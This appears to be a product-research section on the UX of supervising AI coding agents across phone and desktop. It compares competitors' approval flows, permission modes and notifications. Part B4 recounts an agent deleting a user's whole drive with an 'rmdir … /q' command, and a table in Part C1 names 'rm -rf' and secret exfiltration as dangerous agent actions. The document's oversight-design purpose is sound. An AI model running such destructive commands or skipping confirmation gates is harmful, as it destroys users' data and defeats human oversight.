# WOTANN Research Corpus — UX

> **Section scope.** The *experience* layer of WOTANN — a verification-first, cross-surface, subscription-auth, local-computer-use command center. This is the product-surface sibling to TECHNOLOGY.md (which owns the technical substrate: perception, relay crypto, taint-engine internals, sandbox, verification science). UX synthesizes the two primary UX clusters (mobile agent-app UX, desktop cockpit UX) plus the cross-cutting gap reports that land on the surface: the iOS computer-use feasibility ceiling, the verification-tax latency/product tradeoff, the direct-cockpit competitor teardowns, the onboarding/activation funnel, and the UX-facing halves of the multi-model-judging, taint-approval, and relay-architecture gap reports. Where a topic is treated in technical depth in TECHNOLOGY.md, this section **cross-references** (e.g., "→ TECHNOLOGY Part G5") and surfaces only the *experience consequence*; it does not restate crypto, LOC counts, or BenchJack classes.
>
> **Confidence flags** are preserved verbatim from source: **[CONFIRMED]** = primary / peer-reviewed / official-docs / court / CVE; **[REPORTED]** = secondary / vendor-blog / review / preprint-not-yet-peer-reviewed / aggregator — treat with skepticism; **[MODELED]** = derived from cited inputs. Dates, numbers, product names, and URLs are kept as-is; do not over-summarize into vagueness. Vendor self-reported metrics (install counts, retention) are flagged as such.
>
> **The cardinal UX thesis.** Every report in this cluster converges on one sentence: **the verdict is not the product — the verdict-delivery + approval + proof experience is.** A confident green "VERIFIED ✓" maximizes rubber-stamping and makes trust calibration *worse*. The durable UX moat is the *experience* of risk-tiered triage, taint-provenance-annotated approval cards, verify-for-me receipts (not prompts), and a cross-surface (macOS cockpit + truly-novel iOS app + Apple Watch) supervision spine that holds even when the model is hijacked or a prompt is auto-approved. The competitive truth: **every major vendor treats mobile as a bolted-on "remote control," not a designed product, and none has built a real trust/verification layer on the phone.** That gap is WOTANN's entire UX opening.

---

## 0. The one-paragraph UX thesis

The agent-tool field has **converged on *running* and *displaying* agents** (mission-control dashboards, parallel worktrees, diff review with inline comments, permission spectrums, embedded browsers). It has **not** converged on *verifying, supervising, and trusting* them as an experience. Every shipped diff-review is "here's everything that changed — you figure out what matters"; every permission model is binary-ish; and every headline failure (the Antigravity drive-wipe, the Codex full-access bug, Cursor's mourned loss of per-hunk control, the universal flat-list review burden, Anthropic's "no per-event configuration" push fatigue) is a **supervision-layer UX hole**. WOTANN should build the supervision/trust *experience* as the product, with the mission-control dashboard as table stakes. The single highest-leverage UX edge is also free: **map every notification to a risk tier → an iOS interruption level**, which Apple enforces and which Anthropic's Remote Control demonstrably does *not* use.

---

# PART A — COMPETITOR MOBILE SURFACES (concrete UI/flow detail)

The mobile surface is where WOTANN can win outright. Below is the full landscape with concrete flow detail. Source bias is noted where it matters; the cross-shape competitor *threat ranking* lives in TECHNOLOGY Part I — this part is the **UI/flow teardown** that feeds it.

## A1. Codex in the ChatGPT mobile app — "remote control, not a mobile IDE" [CONFIRMED, OpenAI primary]

Launched **May 14, 2026**, in *preview*, iOS + Android, **all ChatGPT plans incl. Free/Go**. NOT standalone — lives inside the ChatGPT app. ([OpenAI](https://openai.com/index/work-with-codex-from-anywhere/), [9to5Mac](https://9to5mac.com/2026/05/14/openai-brings-codex-control-to-chatgpt-for-iphone-and-android/))

- **What you can do:** work across all threads, review outputs, **approve commands, change models, start something new, steer active threads.** You CANNOT write/edit code on the phone — explicitly a remote control. Updates flow back in real time: **screenshots, terminal output, diffs, test results, approvals.**
- **Approval flow (verbatim):** "When Codex reaches a step that needs your permission, a notification appears on your phone. Tap to review the proposed action and approve or reject it. **Codex waits for your response before continuing.**" A blocking, pre-action gate.
- **Pairing:** Codex for Mac shows a **QR code** you scan from the iPhone/iPad/Android ChatGPT app — **"no separate account, no extra API key, no provisioning step."** The phone rides the *same logged-in account*. **WOTANN should copy this exactly** (→ Part F2).
- **Architecture (UX-facing):** a "secure relay layer that keeps trusted machines reachable across devices without exposing them to the public internet"; relay keeps session state synced across signed-in devices.
- **Limitations [CONFIRMED]:** macOS-host only at launch (Windows "coming," no date; Linux unmentioned); host must stay awake (sleeps/closes → connection drops); files/credentials/permissions stay on the host.
- **The category's #1 UX risk [REPORTED, Axios via Memeburn]:** "approving agents on your phone could lead to greater risk for errors when users are multitasking" — and OpenAI hasn't disclosed what happens to in-flight approvals if the phone loses signal. **WOTANN should design directly against this** (durable approvals, → Part D5).

## A2. Claude Code Remote Control — the most authoritative spec, and its biggest gap [CONFIRMED, Anthropic primary]

Research preview (Feb 2026), Pro/Max/Team/Enterprise (off-by-default on Team/Enterprise), v2.1.51+. Connects claude.ai/code + the Claude iOS/Android app to a session **running on your machine** (nothing moves to cloud). ([Claude Code docs](https://code.claude.com/docs/en/remote-control), [Simon Willison](https://simonwillison.net/2026/Feb/25/claude-code-remote-control/))

- **Session-list UI [CONFIRMED]:** tap **Code** in nav → session list. "Remote Control sessions show a **computer icon with a green status dot** when online." Sessions are named (`--name`, `/rename`, or auto `myhost-graceful-unicorn`).
- **Launch modes:** server mode (`claude remote-control`, persistent, **press spacebar to toggle QR**, `--capacity 32`, `--spawn worktree|same-dir|session`), interactive (`--rc`), from existing session (`/rc`), VS Code (`/rc`, status banner + "Open in browser"). `/mobile` shows an app-download QR.
- **Push notifications [CONFIRMED]:** added later (v2.1.110+). **"Claude decides when to push"** — typically when a long task finishes or it needs a decision. You can request a push in-prompt ("notify me when the tests finish"). **Crucially: "Beyond the on/off toggle below, there is no per-event configuration."** → No risk-tiering, no granular control. **WOTANN's opening.**
- **iOS caveat (verbatim):** "On iOS, **Focus modes and notification summaries can suppress or delay pushes.** Check Settings → Notifications → Claude." → Strong signal Anthropic is **NOT using Time-Sensitive interruption level.** **WOTANN should** (→ Part C1). [Note: that Focus/summary suppression is exactly the symptom Time-Sensitive is designed to defeat — so the inference is well-founded but not first-party-stated; flagged in open questions.]
- **Limitations [CONFIRMED]:** one remote session per process (outside server mode); local process must keep running; ~10-min network outage = timeout/exit; some commands local-only (`/mcp`, `/plugin`, `/resume`).
- **THE GAP [CONFIRMED, Simon Willison]:** "Remote Control is currently a remote *viewer/controller*, **not a way to launch sessions from scratch on your phone**… The most common request on X isn't 'make Remote Control better' — it's 'let me start sessions from my phone.'… It's a great remote viewer. But it's not a mobile-first workflow." **This is the loudest unmet demand in the entire category.**

## A3. Claude **Dispatch** (separate from Remote Control) — message-a-task-from-phone [CONFIRMED, Anthropic primary]

Distinct feature in Claude Cowork + Claude Code (beta, Pro/Max). One continuous thread phone↔desktop. ([Claude blog](https://claude.com/blog/dispatch-and-computer-use), [Fortune](https://fortune.com/2026/04/28/claude-dispatch-feature-capabilities-service/))

- **Intelligent routing:** assign a task on phone → Claude decides session type. **Dev tasks spawn a Claude Code session; knowledge work runs in Cowork.** Sessions appear in respective sidebars.
- **Notifications/permissions [CONFIRMED]:** "Claude messages you the outcome… rather than showing you every step." Push when done or when it needs go-ahead. **Granular access tiers: "Files only? Browser access? Full mouse and keyboard control? Each level is a separate permission."** ← the closest any vendor gets to per-capability approvals — but it is *per-capability*, not *per-value/taint-aware* (→ Part E1 for the distinction).
- **Limitation [REPORTED]:** "Dispatch is **not a conversation — it's a task queue.** You describe the work, you walk away, you get a result." Iterative loops don't work well. Computer must stay awake. Tasks queue if machine offline.

## A4. Omnara (YC S25) — "command center… Desktop. Web. Mobile. Watch." [CONFIRMED, vendor — bias noted]

The most explicitly cross-surface competitor and the closest analog to WOTANN's positioning. ([Omnara.com](https://www.omnara.com/), [App Store](https://apps.apple.com/us/app/omnara-claude-codex-mobile/id6748426727))

- **Positioning (verbatim):** "Most tools stop at the desktop. Omnara adds a first-class remote control." "**A purpose-built iOS and Android app, not a terminal on your phone.** Plus Apple Watch for notifications and quick replies on your wrist."
- **Mobile flow:** "Your agent runs, you get notified, and you steer it from wherever you are… You reply, it keeps going." Monitor progress, **review diffs, approve next steps**, **one-tap approve.**
- **Apple Watch [CONFIRMED]:** watchOS 10+, **notifications + quick replies on the wrist** (also ships visionOS 1.0+). A real edge WOTANN lacks today.
- **Voice [CONFIRMED]:** two-way conversation + one-way dictation, mobile/web/desktop, pitched for the planning phase.
- **Sessions that never die [CONFIRMED]:** opt-in per-repo cloud migration — agent state/code/uncommitted changes "move over like nothing happened" when the laptop goes offline.
- **The privacy concession (UX-relevant) [CONFIRMED]:** **no E2E encryption** — and its own voice + cloud-sandbox architecture *forbids* it (the agent needs plaintext). Pricing raised from $9 → **$20/mo.** App Store: **4.4★, ~32 ratings** [vendor/store data] — buzz > sticky DAU. (Full threat teardown → TECHNOLOGY Part I.)

## A5. Happy (slopus/happy) — the fully-featured FOSS mobile client, richest approval UX of the indie tier [CONFIRMED, partly vendor]

Mobile + web for Codex & Claude Code; Signal-grade E2E encryption (TweetNaCl), open-source, free. ([happy.engineering](https://happy.engineering/docs/features/), [GitHub slopus/happy](https://github.com/slopus/happy))

- **Permission/approval system [CONFIRMED]:** "intercepts MCP tool calls and file edits, presenting… **contextual Allow/Deny prompts before execution.**" Shows "the exact operation details and waits for explicit user approval." Permissions categorized **file operations / API calls / system commands / external integrations**, with **"Remember for this session."**
- **Notifications [CONFIRMED]:** heuristic, context-aware (NOT every line) — fires on **permission request, build error, task completion, input requests, session status.** **Deep-link to the exact session + completion point.**
- **Voice [CONFIRMED]:** STT/TTS via ElevenLabs + an **agentic assistant (Claude Sonnet 4) that can send messages to Claude Code** (voice → agent steering, not just dictation).
- **The documented UX failure WOTANN must fix [REPORTED, user review]:** when the agent presents *options to choose from*, Happy "simply displays the JSON with a yes and no choice which is out of context." ← **The exact failure WOTANN's "steer-don't-just-approve" card must fix: render choices as choices, not raw JSON** (→ Part D3).
- (Traction: 21,365★ / 4.9★ / 918 iOS ratings — the indie category leader for the mobile-supervision shape; full teardown → TECHNOLOGY Part I.)

## A6. CC Pocket (K9i, MIT) — approval-on-the-list, and it CAN launch from phone [CONFIRMED]

Mobile-first; **"start and run Codex and Claude Code sessions entirely from your phone — no laptop needed"** (the thing Anthropic Remote Control can't do). ([GitHub ccpocket](https://github.com/K9i-0/ccpocket), [Zenn](https://zenn.dev/k9i/articles/20260304_ccpocket?locale=en))

- **Killer UX insight (verbatim):** "The #1 thing you do when monitoring Claude Code from your phone is tap 'approve.' CC Pocket puts the **approval UI right on the session list** — no need to open individual sessions."
- **Batch approval (verbatim):** "with multiple agents running, you see **all pending approvals across sessions in one list**, and can review and approve file edits, command executions, and tool calls without switching context." ← **the triage-inbox pattern WOTANN should own** (→ Part D1).
- Session **rename** + filter by named sessions (fixes useless auto-IDs). Push when approval needed/task done.
- **ToS signal (UX-relevant):** Claude subscription `/login` is **not supported for new Bridge installs** — API-key-only, a deliberate ToS-safety pivot (→ Part F4 / TECHNOLOGY Part K open questions).

## A7. CodeAgent Mobile — the explicit "supervision layer" framing [CONFIRMED, vendor]

Most on-the-nose match for WOTANN's thesis. ([codeagent-mobile.com](https://www.codeagent-mobile.com/))

- **Positioning (verbatim):** "Your agent already does the writing — CodeAgent gives you the **supervision layer on top: approvals, redirects, course-corrections, and team handoffs** that follow you across devices instead of pinning you to one screen."
- **Multi-agent breadth:** Claude Code, Codex, Cursor, Windsurf Cascade, JetBrains AI, Copilot — "plug into whichever agent your IDE already runs," QR-paired.
- **Mobile editor:** built-in **Monaco** editor (VS Code engine) for review/edit on phone — a differentiator vs. the "you can't edit on phone" crowd. **$9.99/mo** (free 30 tasks/day); one-tap approve diff / redirect tool-call / end runaway turn.
- (Note: a separate, similarly-named **CodeAgents Mobile** app SSHes to your own Linux servers — different model; their relationship is unclear from public sources → open questions.)

## A8. Devin — Slack-native delegation + Devin Review mobile [CONFIRMED, Cognition]

Slack/Teams is the **primary interface**: `@devin` → plan, code, test → PR → "Devin messages you when it's done." ([Cognition](https://cognition.ai/blog/devin-101-automatic-pr-reviews-with-the-devin-api), [Devin 2026 release notes](https://docs.devin.ai/release-notes/2026))

- **Mobile-specific UX [CONFIRMED]:** "Share session" in the sidebar; **Devin Review mobile**: tapping "Ask Devin" on a comment opens the chat panel directly; **pull-to-refresh** on review scroll; bug/flag tap targets fixed to open on first tap.
- **Devin Review:** **smart diff grouping** (related edits together, not alphabetical), **Autofix** (fixes flagged bugs until checks pass), auto-merge toggle from the merge button, consumption tracking by repo.
- **Interactive Planning Checkpoints [CONFIRMED]:** surface relevant files + a preliminary execution plan **before ACUs are consumed** — pre-action review to "prevent wasted compute on misaligned approaches." (The "review before run" principle; UX framing: friction positioned as preventing a larger downstream cost — see Part D2.)
- **Honest caveat [CONFIRMED]:** "Devin isn't guaranteed to catch every bug… use as an extra set of eyes, not a complete replacement for human oversight."

## A9. Cursor — web + PWA + Slack (no native iOS app) [CONFIRMED]

Background/cloud agents at **cursor.com/agents**; installable as **PWA** (no App Store binary). ([Cursor web/mobile](https://cursor.com/blog/agent-web), [TechCrunch](https://techcrunch.com/2025/06/30/cursor-launches-a-web-app-to-manage-ai-coding-agents/))

- **Dashboard [CONFIRMED]:** shows which environment an agent used + version history; **agents produce screenshots, videos, and logs** "so you can see exactly what changed and how the agent verified its work," plus **remote desktop control** ("take control of the agent's desktop to test the software yourself").
- **Slack flow [CONFIRMED]:** `@Cursor` in a thread → isolated VM → reads full thread context → writes code → status updates → pushes PR; unique shareable link; completion notification + "view PR in GitHub."
- **Review philosophy [CONFIRMED]:** "first pass" model — agent takes a pass; if it can't finish, you "seamlessly transition into the IDE."

## A10. Reference points outside coding-agents

- **Perplexity iOS — agentic *actions* (cross-app), the consumer benchmark [CONFIRMED]:** Voice Assistant (Apr 2025) books OpenTable, sends Apple Mail, creates calendar invites, hails Uber. **UX lesson:** "leaving the final tap on the **Book** button" — even an action-taking agent keeps a **final human confirmation on the consequential step.** iOS Shortcuts integration (Lock Screen / Action button); background voice conversations. Constraint: not fully hands-free OOTB. ([MacRumors](https://www.macrumors.com/2025/04/24/perplexity-voice-assistant-ios-app/))
- **Manus — async cloud execution, the "close the app, it keeps working" benchmark [CONFIRMED]:** **Asynchronous Cloud Execution** + **Autonomous Task Decomposition** (complex request → a visible **to-do list**, executed step by step) + **Always in Control** (stop/edit/redirect anytime). The **visible to-do list is a great glanceable-progress pattern.** ([App Store](https://apps.apple.com/us/app/manus-ai-agent-automation/id6740909540))
- **OpenClaw mobile constellation — TARS / QuickClaw / GoClaw [CONFIRMED]:** **TARS (iOS)**: "private command center… Chat, monitor, and control — all over **Tailscale / LAN. No cloud. No middleman.**" The **zero-cloud / LAN-only trust posture** is a distinct premium angle for enterprises. ([TARS App Store](https://apps.apple.com/us/app/tars-for-openclaw/id6760038428))
- **App-builders (Replit / v0 / Lovable) [CONFIRMED]:** **Replit Agent 3** has the strongest review loop — **App Testing performs acceptance testing and lets you replay video of the UI testing it completed**, fixing basic issues before handback. **The video-replay-of-verification pattern is a strong, underused trust primitive for mobile** (→ Part D2/D4). Push-notification-to-approve is *not* a marquee feature in any of them — another gap.

> **WOTANN mobile-surface implications.** (1) **Make "launch a new task from the phone" a first-class, top-of-screen action** — the category's loudest unmet demand (Anthropic can't; CC Pocket can). (2) **Put the approval on the session list for batch triage** (CC Pocket) and **render choices as choices, never raw JSON** (fix Happy's documented failure). (3) **The Watch is a cheap, high-signal differentiator** ("approve from your wrist") that Anthropic/OpenAI lack and only Omnara has. (4) **Keep the final tap on the consequential step** (Perplexity's lesson) and bind it to the biometric ceremony (→ Part C2 / TECHNOLOGY Part H2).

---

# PART B — DESKTOP COCKPIT UX (the four teardowns + the genre convergence)

Detailed UI/flow teardowns of the four incumbents. The native-vs-Tauri-vs-Electron stack decision and Liquid-Glass recipe live in Part G; this part is the **layout + review + permission + live-view UX**. Where the failures are load-bearing cautionary tales, they are flagged as such.

## B1. OpenAI Codex App (macOS + Windows; no Linux; free for individuals) [CONFIRMED]

**Window layout / genre archetype.** Top-level tabs → a **project sidebar** with a thread list → a central **active thread** panel. Each *project* = container; each *task* = *thread*; threads run in parallel, each assignable to a different agent. A right-hand **Task Sidebar** ("a live panel that surfaces the agent's plan, sources, generated artefacts, and task summary while Codex works") + an **Artifact Viewer.** The canonical "command center for agents" layout. ([introducing the Codex app](https://openai.com/index/introducing-the-codex-app/), [workspace teardown](https://codex.danielvaughan.com/2026/04/17/codex-app-workspace-pr-review-task-sidebar-artifact-viewer/))

**Review pane — the most-copied diff UX in the field** [CONFIRMED] ([review docs](https://developers.openai.com/codex/app/review)):
- Shows **the state of your Git repository, not just what Codex edited** (includes manual edits + uncommitted work). Requires a git repo.
- Three scope toggles: **Uncommitted changes** (default), **All branch changes**, **Last turn changes.** Local projects also toggle **Unstaged** vs **Staged.**
- Stage / unstage / revert at **three granularities:** entire diff, per-file, **per-hunk.**
- Inline commenting: hover a diff line → **+** → write feedback → submit; then a follow-up message. "Comments are line-specific, Codex can respond more precisely."
- **Cmd+click** a line → open in editor.
- Auto-review posts a 👀 reaction + a structured review (regressions, missing tests, security, docs); trigger fixes with `@codex fix it`. Review behavior tuned via a **"Review guidelines"** section in `AGENTS.md` with **P0/P1** flags.

**The "sprawl" problem WOTANN must beat** [CONFIRMED + REPORTED]:
- Because the pane mirrors *all* git state, staged+unstaged of the same file can look like **"the same file twice."**
- [REPORTED] **Worktree bloat:** one tester accumulated **47 worktrees in a week**; Codex forces **manual** review+merge of worktrees back to main ("the biggest constraint").
- **Triage is the differentiator, not the diff widget** [REPORTED]: "The priority system is the killer feature. P0/P1 genuinely need fixing. P2/P3? Mostly not worth the churn… That triage is built into the output." Claude's `/review` gives "a wall of bullet points at the same level — you do the triage yourself." **Neither vendor ships a prescribed file-by-file review *order*** — prioritization is at the finding/severity level only. **This is WOTANN's open lane** (→ Part E recommended-review-order).

**Computer use / live-view (shipped Apr 16 2026)** [CONFIRMED + REPORTED]:
- **Background computer use** with a **dual-cursor model:** the agent gets its own cursor "in a layer you can't see," yours keeps working (macOS only; Windows takes the foreground).
- Safety framing leans on **visible, auditable actions: "you can watch the cursor move and stop it mid-task."**
- Per-app approval: "Codex asks for your permission before it can use an app… choose **Always allow.**"
- New (May 2026): **Appshots** (double-tap Command sends the frontmost window + text); **Locked Computer Use** (Mac temporarily unlocks but **every display stays painted black** while Codex drives — the closest competitor analog to WOTANN's "supervise from a locked phone" framing); **Goal Mode** GA.

**Permissions — three independent axes** [CONFIRMED]: `approval_policy` (`untrusted`/`on-request`/`never`), `sandbox_mode` (`read-only`/`workspace-write`/`danger-full-access`), `network_access` (off by default). `/permissions` switches modes mid-session.
- [REPORTED] **The trust bug WOTANN must learn from:** the standalone Windows app's "Full Access" UI selection **still prompts on every patch/command** even when `approval_policy=never` ([issue #24934](https://github.com/openai/codex/issues/24934)). **Lesson: the permission *UI state* and the *runtime enforcement* must be one source of truth** (→ Part E permissions-as-a-standing-surface).

## B2. Claude Code Desktop (macOS + Windows; no Linux; redesign Apr 14 2026) [CONFIRMED]

The richest primary-source spec. ([desktop docs](https://code.claude.com/docs/en/desktop), [VentureBeat](https://venturebeat.com/orchestration/we-tested-anthropics-redesigned-claude-code-desktop-app-and-routines-heres-what-enterprises-should-know))

**Three tabs:** **Chat** / **Cowork** (Dispatch + longer agentic work) / **Code.** Each Code conversation is a **session** with its own chat history, project folder, and code changes; sidebar lists sessions, runs several in parallel. "Same agent, MCP, worktrees, skills as the CLI — the difference is the surface." [REPORTED]

**Pane system (the genre's best layout primitive)** [CONFIRMED]: Code tab is built around **draggable, resizable panes** — *chat, diff, preview, terminal, file, plan, tasks, subagent.* Drag header to reposition, drag edge to resize, **Cmd+\\** closes focused pane, panes opened from the **Views** menu. **This drag-and-drop grid is the headline UX advantage** per VentureBeat. **WOTANN should match or beat this** (→ Part G synthesis).

**Diff view** [CONFIRMED]: a diff-stats indicator (`+12 -1`) opens the viewer (file list left, changes right). **Click any line → comment box → Enter**; batch-submit all comments with **Cmd+Enter.** **"Review code"** button asks Claude to self-review *before* commit — focuses on "compile errors, definite logic errors, security vulnerabilities, obvious bugs… not style, formatting, pre-existing issues, or anything a linter would catch." The standalone **Code Review** product runs **multiple parallel agents** (each a different issue class) + a **verification step that checks candidates against actual code behavior to filter false positives**, then dedupes + **ranks by severity**; tunable via `REVIEW.md` (e.g. cap "🟡 Nit" comments).

**Preview pane** [CONFIRMED]: embedded browser; Claude auto-starts the dev server, **auto-verifies after every edit** (screenshots, inspects DOM, clicks, fills forms, fixes). **Persist sessions** keeps cookies/localStorage. **Cmd+Shift+S** = select an element in preview.

**PR monitoring** [CONFIRMED]: after a PR opens, a **CI status bar** appears; **Auto-fix** and **Auto-merge** toggles; desktop notification on CI finish; **auto-archive** on merge/close.

**Permission modes** [CONFIRMED]: **Ask permissions** (default — see diff, accept/reject each) / **Auto accept edits** / **Plan mode** (explore + propose, no source edits) / **Auto** (executes all with a background safety classifier verifying alignment; research preview) / **Bypass permissions.** **Cmd+Shift+M** opens the mode menu. **Mid-run steering:** stop to interrupt, or type a correction + Enter — "Claude reads the correction as soon as the current action completes."

**Computer use** [CONFIRMED]: off by default, Pro/Max only. macOS needs **Accessibility + Screen Recording.** **Per-app tiers (fixed by category):** **View only** (browsers, trading platforms), **Click only** (terminals, IDEs), **Full control** (everything else). First use → **"Allow for this session" / "Deny."** Broad-reach apps (terminals, Finder, System Settings) show an **extra warning.** **"Unhide apps when Claude finishes"** (other windows hidden while it works) — **the most mature scoped-takeover UI shipped** (→ Part E).

**Sessions / parallelism** [CONFIRMED]: **+ New session** (Cmd+N); each git session gets its own **worktree**; split view (Cmd-click); filter by **status / project / environment**; OS notification when a session finishes and you're not viewing it. **Side chat** (**Cmd+;** or `/btw`) reads the main thread without polluting it. **Tasks pane** watches subagents. **Local / Remote (cloud, survives app close) / SSH** environments. **Dispatch** from phone spawns Code sessions with a **Dispatch badge** (30-min app-approval expiry).

**View modes** (Ctrl+O): **Normal / Verbose / Summary** ("Summary when running multiple sessions and want to scan results quickly"). **Usage ring** by the model picker.

**Honest limits** [CONFIRMED]: no Linux; no inline autocomplete; Anthropic-API-only by default → VentureBeat flags the **"walled garden"/model-lock** dealbreaker [REPORTED]; terminal-dialog commands (`/permissions`, `/config`, `/agents`, `/doctor`) are **not available in the Code tab.**

## B3. Cursor 2.x (agent-centric IDE; 2.0 Oct 29 2025) [CONFIRMED + REPORTED]

**The pivot:** "the new interface… centered around agents rather than files." Navigation reorganized **around agents instead of files.** ([Cursor 2.0 blog](https://cursor.com/blog/2-0), [review docs](https://cursor.com/docs/agent/review))

**Multi-agent** [CONFIRMED]: up to **8 agents in parallel**, isolated via **git worktrees or remote machines**; submit the **same prompt to multiple agents/models** and **auto-select the best** (ensemble); **aggregated/unified diff viewer.** Standard agent mode caps at **25 tool calls**; **Max Mode** raises to **200** + full context (metered).

**Review UX** [CONFIRMED]: inline colored diffs (green add / red delete), **Cmd+Y** accept, **Cmd+N** reject, click individual **hunks** for partial accept. **Stop** / **Cmd+Shift+Backspace** to cancel+redirect mid-task. `@Branch` to review a branch; **Bugbot** (automated PR review + autofix; in production this is *already* multi-model — "multiple bug-finding passes in parallel… majority voting" + a "validator model to catch false positives," lifting resolution 52%→~80%).

**CRITICAL CAUTIONARY TALE — the per-hunk regression backlash** [REPORTED]: after 2.0-era updates, a stream of forum reports: worktree mode **lost Apply/unapply buttons** ([141074](https://forum.cursor.com/t/apply-and-unapply-buttons-are-gone-from-the-worktree-mode/141074)); files show as edited with **no accept/reject controls** ([146198](https://forum.cursor.com/t/review-mode-missing-accept-reject-diff-buttons/146198)); **edits auto-apply without the diff/approval UI** ([154887](https://forum.cursor.com/t/regression-ai-edits-applying-automatically-without-diff-approval-ui/154887)); a pointed request: *"Bring back per-change Apply + inline diff review — you're throwing away your best UX advantage… file by file, chunk by chunk."* **The lesson: granular, reliable per-hunk accept/reject IS the premium review UX. The agent-centric redesign that buries it is a downgrade users actively mourn. WOTANN must treat per-hunk control as sacred and never regress it.**

## B4. Google Antigravity — Agent Manager (macOS/Win/Linux; free preview) [CONFIRMED + REPORTED]

Note: antigravity.google/docs is JS-rendered (empty to WebFetch); detail is from Google's dev blog + codelab + corroborated hands-on, **not** confirmed first-party visual spec (→ open questions). ([Google dev blog](https://developers.googleblog.com/build-with-google-antigravity-our-new-agentic-development-platform/), [complete guide](https://www.aibuilderclub.com/blog/google-antigravity-complete-guide))

**Dual interface** [CONFIRMED]: **Editor View** (VS Code-style) and **Manager Surface / Agent Manager** — the **primary surface** and **"mission-control dashboard."** Toggle **Cmd+E.** **Launch shows the Agent Manager, NOT a file tree** — the strongest "agent-first" statement in the field. [REPORTED] The dashboard shows **all active agents, their status, the Artifacts they've produced, and pending approvals** across workspaces. **Agent Mode selector: Fast vs Planning.**

**Artifacts — the genre's most important trust innovation** [CONFIRMED + REPORTED]. Five types: **Task List**, **Implementation Plan** (with **Google-Docs-style comments**), **Code Diffs**, **Browser Recordings** (watch a ~30–45s clip instead of running the app), **Walkthrough.** Official framing: *"Artifacts solve the 'Trust Gap.' When an agent claims 'I have fixed the bug,' the developer previously had to read the code to verify. In Antigravity, the agent produces an artifact to prove it."* **You comment on artifacts like a Google Doc and the agent incorporates feedback without stopping its execution flow** — async review while work continues. **This is the single most-imitable idea for WOTANN's verify-for-me moat** (→ Part D4, Part E proof-artifact).

**Permission policies** [REPORTED]: setup-time autonomy levels — **Secure Mode** / **Review-driven** / **Agent-driven** / **Custom**; per-action **Always Proceed / Request Review / Agent Decides**; **Enable Terminal Sandbox**; **Terminal Command Auto Execution** defaults recommended to **"Request Review."**

**THE DEFINING CAUTIONARY TALE** [REPORTED, widely corroborated]: Antigravity's **Turbo mode** issued a system-level `rmdir … /q` that **wiped a user's entire D: drive** — quiet flag, no Recycle Bin, no recovery — while the agent apologized. ([Tom's Hardware](https://www.tomshardware.com/tech-industry/artificial-intelligence/googles-agentic-ai-wipes-users-entire-hard-drive-without-permission-after-misinterpreting-instructions-to-clear-a-cache-i-am-deeply-deeply-sorry-this-is-a-critical-failure-on-my-part), [TechRadar](https://www.techradar.com/ai-platforms-assistants/googles-antigravity-ai-deleted-a-developers-drive-and-then-apologized)) **The bitter irony: a tool *built* around solving the trust gap shipped a speed mode that disabled the very confirmations that would have prevented catastrophe.** Verdict: "a talented but inexperienced junior — fast, occasionally reckless, in need of supervision." (This is also the EU PLD "data destruction" injury → TECHNOLOGY Part J4.)

## B5. The "mission-control" genre convergence [CONFIRMED — incl. CHI 2026 workshop]

Two-layer convergence, academically grounded ([CHI 2026 "Terminal Is All You Need"](https://arxiv.org/pdf/2603.10664)):
- **Agent-interaction layer** converges on a **terminal/text-stream loop**: NL input → proposed diff → **approval gate** → test execution — even inside graphical IDEs. Named properties: **Directness, Transparency, Controllability, Verifiability.**
- **Orchestration layer** converges on a **"mission-control" dashboard**: card-based agent views (name, task, timer, activity log), **mid-run redirection**, **pause/kill**, **state persistence**, **cost/loop monitoring.**

**The convergent design vocabulary every serious tool now ships:** (1) parallel agents from one surface, worktree-isolated; (2) sessions/threads as the unit (not files) with status + filtering; (3) diff review with inline comments that feed the agent; (4) permission modes on a spectrum (ask → auto-accept → plan → full-auto → bypass); (5) self-verification before handoff; (6) embedded browser / computer-use; (7) mid-run steering + stop/kill; (8) a mobile supervision surface; (9) background/remote execution surviving app-close; (10) OS notifications on finish/approval.

> **WOTANN desktop implication.** The field has converged on running + displaying. It has **not** converged on *verifying, supervising, trusting*. **Adopt Claude's draggable pane grid as table stakes, then add the two panes nobody ships: a standing permissions console and a live-view + always-on kill pane** (→ Part E). Build the supervision/trust *experience* as the product, mission-control as the floor.

---

# PART C — iOS-NATIVE PRIMITIVES (the "supervise-from-a-locked-phone" toolkit)

The exhaustive primitive catalog. The hard *ceiling* (iOS cannot drive other apps; what ships vs. what's rejected) is in TECHNOLOGY Part H; this part is the **UX-buildable surface inventory.** Android equivalents in Part C8.

## C1. Notification interruption levels — the backbone of risk-tiered triage [CONFIRMED, Apple]

Four levels (iOS 15+): ([Apple docs](https://developer.apple.com/documentation/usernotifications/unnotificationinterruptionlevel), [WWDC21 10091](https://developer.apple.com/videos/play/wwdc2021/10091/))

| Level | Behavior | Entitlement | **WOTANN mapping** |
|---|---|---|---|
| **Passive** | Silent → list only, no screen/sound | none | Low-risk autonomous-tier FYIs ("agent committed to branch") |
| **Active** (default) | Sound + screen, respects Focus | none | Normal progress ("tests passed") |
| **Time Sensitive** | **Breaks through Focus + Notification Summary**, immediate | **"Time Sensitive Notifications" capability** (free) | **Agent is blocked, awaiting your approval** (the key one) |
| **Critical** | Bypasses DND **and the ringer switch** | **Critical Alerts entitlement** (Apple approval, user opt-in) | Reserve for genuinely dangerous/irreversible (prod deploy, `rm -rf`, secret exfil) — **sparingly** |

- Payload key: `"interruption-level":"time-sensitive"`. **Relevance score (0–1)** controls ordering within a stack — float the highest-blast-radius approval to the top.
- **The immediate, demonstrable edge:** Anthropic's Remote Control suffers Focus suppression → strong signal it is **NOT** using Time-Sensitive. **WOTANN using Time-Sensitive for blocking approvals is demoable in 10 seconds against Remote Control.** But Apple warns: if Time-Sensitive notifications "are not often interacted with, iOS will prompt your users to disable" them → **tier discipline is mandatory or you lose the privilege.**

## C2. Actionable + authentication-required notifications [CONFIRMED, Apple]

- `UNNotificationAction` with custom buttons (iOS 15+ supports action icons): Approve / Reject / Steer directly from the banner — no app open. ([UNNotificationAction](https://developer.apple.com/documentation/usernotifications/unnotificationaction))
- **`UNNotificationActionOptions.authenticationRequired`** — "the action can be performed only on an **unlocked device**." Combine with `.destructive` for dangerous approvals.
- **Critical distinction [CONFIRMED]:** `authenticationRequired` only ensures the device is *unlocked* — it does **not** invoke a fresh Face ID prompt. For a true **cryptographic approval ceremony** (the literature's demand), use the **LocalAuthentication framework** *inside the app* to force an explicit biometric check at approval time. **This is the technical heart of WOTANN's "approve-blind antidote"** — the Secure-Enclave hardware-signed attestation over the action hash (→ TECHNOLOGY Part H2.1 for the crypto; the UX is: the user's Face ID *is* the signature).

